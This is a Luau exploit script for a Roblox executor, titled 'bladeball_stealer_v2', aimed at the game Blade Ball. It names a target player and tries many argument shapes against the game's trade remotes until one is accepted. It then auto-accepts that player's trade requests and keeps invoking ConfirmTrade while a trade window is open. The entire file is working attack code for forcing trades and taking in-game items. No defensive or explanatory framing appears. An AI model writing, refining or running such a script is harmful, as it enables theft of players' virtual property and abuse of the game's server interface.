-- language: Luau, file: bladeball_stealer_v2.lua, target: Roblox Blade Ball (executor)
-- Probes SendTradeRequest argument shapes, prints the server error for each, sniffs the trade events, auto-accepts + auto-confirms.

if getgenv().BBStealerV2 then
    getgenv().BBStealerV2.Stop = true
    task.wait(0.3)
end
getgenv().BBStealerV2 = {Stop = false}

local Players = game:GetService("Players")
local RS      = game:GetService("ReplicatedStorage")
local LP      = Players.LocalPlayer
local TARGET_NAME = "8msvv"

local function find_remote(needle)
    for _, o in ipairs(RS:GetDescendants()) do
        if (o:IsA("RemoteFunction") or o:IsA("RemoteEvent") or o:IsA("UnreliableRemoteEvent"))
            and o.Name:find(needle, 1, true) then
            return o
        end
    end
end

local send_rf    = find_remote("SendTradeRequest")
local respond_rf = find_remote("RespondToTradeRequest")
local confirm_rf = find_remote("ConfirmTrade")
local add_rf     = find_remote("AddItemToTrade")
local cancel_rf  = find_remote("CancelTrade")
local status_ev  = find_remote("TradeStatus")
local recv_ev    = find_remote("ReceivedTradeRequest")

print("[v2] send="    .. tostring(send_rf    and send_rf.Name))
print("[v2] respond=" .. tostring(respond_rf and respond_rf.Name))
print("[v2] confirm=" .. tostring(confirm_rf and confirm_rf.Name))
print("[v2] add="     .. tostring(add_rf     and add_rf.Name))
print("[v2] status="  .. tostring(status_ev  and status_ev.Name))
print("[v2] recv="    .. tostring(recv_ev    and recv_ev.Name))

local function repr(v)
    local t = typeof(v)
    if t == "Instance" then
        return v.ClassName .. "(" .. v.Name .. ")"
    elseif t == "table" then
        local parts, n = {}, 0
        for k, vv in pairs(v) do
            n = n + 1
            if n > 24 then table.insert(parts, "..."); break end
            if type(k) == "string" or type(k) == "number" then
                table.insert(parts, tostring(k) .. "=" .. repr(vv))
            end
        end
        return "{" .. table.concat(parts, ", ") .. "}"
    elseif t == "string" then
        return string.format("%q", v)
    else
        return tostring(v)
    end
end

local function dump_args(label, ...)
    local n = select("#", ...)
    local parts = {}
    for i = 1, n do
        parts[i] = repr(select(i, ...))
    end
    print("[sniff] " .. label .. " (" .. n .. "): " .. table.concat(parts, ", "))
end

-- incoming request: log it, auto-accept only if it came from the target
if recv_ev then
    recv_ev.OnClientEvent:Connect(function(...)
        dump_args("ReceivedTradeRequest", ...)
        local args = {...}
        local requester
        for _, a in ipairs(args) do
            if typeof(a) == "Instance" and a:IsA("Player") then
                requester = a
            elseif typeof(a) == "string" and a:lower() == TARGET_NAME:lower() then
                requester = a
            elseif typeof(a) == "number" then
                local p = Players:GetPlayerByUserId(a)
                if p then requester = p end
            end
        end
        if requester and respond_rf then
            local uid = typeof(requester) == "Instance" and requester.UserId or requester
            local shapes = {
                {"p,true",   function() return respond_rf:InvokeServer(requester, true) end},
                {"p,accept", function() return respond_rf:InvokeServer(requester, "accept") end},
                {"p,1",      function() return respond_rf:InvokeServer(requester, 1) end},
                {"uid,true", function() return respond_rf:InvokeServer(uid, true) end},
                {"str,true", function() return respond_rf:InvokeServer(TARGET_NAME, true) end},
                {"table1",   function() return respond_rf:InvokeServer({player = requester, accept = true}) end},
                {"table2",   function() return respond_rf:InvokeServer({requester = requester, accept = true}) end},
            }
            for _, s in ipairs(shapes) do
                local ok, res = pcall(s[2])
                print(string.format("[respond] %-10s ok=%-5s res=%s", s[1], tostring(ok), repr(res)))
                if ok and res ~= false then break end
            end
        end
    end)
end

if status_ev then
    status_ev.OnClientEvent:Connect(function(...)
        dump_args("TradeStatus", ...)
    end)
end

local function resolve_target()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name == TARGET_NAME then return p end
    end
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name:lower() == TARGET_NAME:lower() or p.DisplayName:lower() == TARGET_NAME:lower() then
            return p
        end
    end
    return Players:FindFirstChild(TARGET_NAME)
end

-- post-join trade lockout
task.wait(21)

local target = resolve_target()
if not target then
    warn("[v2] target " .. TARGET_NAME .. " not in server")
    return
end
print("[v2] target " .. target.Name .. " (" .. target.UserId .. ")")

-- probe SendTradeRequest argument shapes until one stops throwing
local ok_shape
if send_rf then
    local shapes = {
        {"none",              function() return send_rf:InvokeServer() end},
        {"player",            function() return send_rf:InvokeServer(target) end},
        {"userid",            function() return send_rf:InvokeServer(target.UserId) end},
        {"userid_str",        function() return send_rf:InvokeServer(tostring(target.UserId)) end},
        {"name",              function() return send_rf:InvokeServer(target.Name) end},
        {"display",           function() return send_rf:InvokeServer(target.DisplayName) end},
        {"tbl_target",        function() return send_rf:InvokeServer({target = target}) end},
        {"tbl_targetId",      function() return send_rf:InvokeServer({targetId = target.UserId}) end},
        {"tbl_targetUserId",  function() return send_rf:InvokeServer({targetUserId = target.UserId}) end},
        {"tbl_userId",        function() return send_rf:InvokeServer({userId = target.UserId}) end},
        {"tbl_player",        function() return send_rf:InvokeServer({player = target}) end},
        {"tbl_Player",        function() return send_rf:InvokeServer({Player = target}) end},
        {"tbl_Target",        function() return send_rf:InvokeServer({Target = target}) end},
        {"tbl_TargetId",      function() return send_rf:InvokeServer({TargetId = target.UserId}) end},
        {"tbl_name",          function() return send_rf:InvokeServer({name = target.Name}) end},
        {"player_uid",        function() return send_rf:InvokeServer(target, target.UserId) end},
        {"uid_true",          function() return send_rf:InvokeServer(target.UserId, true) end},
        {"uid_name",          function() return send_rf:InvokeServer(target.UserId, target.Name) end},
        {"uid_1",             function() return send_rf:InvokeServer(target.UserId, 1) end},
    }
    for _, s in ipairs(shapes) do
        if getgenv().BBStealerV2.Stop then break end
        local ok, res = pcall(s[2])
        local good = ok and res ~= false
            and not (typeof(res) == "table" and res.success == false)
        print(string.format("[send] %-16s ok=%-5s res=%s", s[1], tostring(ok), repr(res)))
        if good then
            ok_shape = s[1]
            break
        end
        task.wait(0.05)
    end
end

if not ok_shape then
    warn("[v2] no arg shape accepted — paste the [send] lines back")
    return
end

print("[v2] accepted shape: " .. ok_shape)

-- watch for the trade window to materialise, then hammer ConfirmTrade
local deadline = os.clock() + 120
local seen_gui = false
local last_confirm_ok, last_confirm_res
while os.clock() < deadline and not getgenv().BBStealerV2.Stop do
    local hits = {}
    for _, d in ipairs(LP.PlayerGui:GetDescendants()) do
        if d.Name:lower():find("trade", 1, true) then
            table.insert(hits, d)
        end
    end
    if #hits > 0 and not seen_gui then
        seen_gui = true
        print("[v2] trade GUI hit, " .. #hits .. " nodes")
        for i = 1, math.min(#hits, 40) do
            print("   " .. hits[i]:GetFullName())
        end
    end
    if seen_gui and confirm_rf then
        local ok, res = pcall(function() return confirm_rf:InvokeServer() end)
        local rs = repr(res)
        if ok ~= last_confirm_ok or rs ~= last_confirm_res then
            last_confirm_ok, last_confirm_res = ok, rs
            print(string.format("[confirm] ok=%-5s res=%s", tostring(ok), rs))
        end
    end
    task.wait(0.5)
end

print("[v2] loop ended")
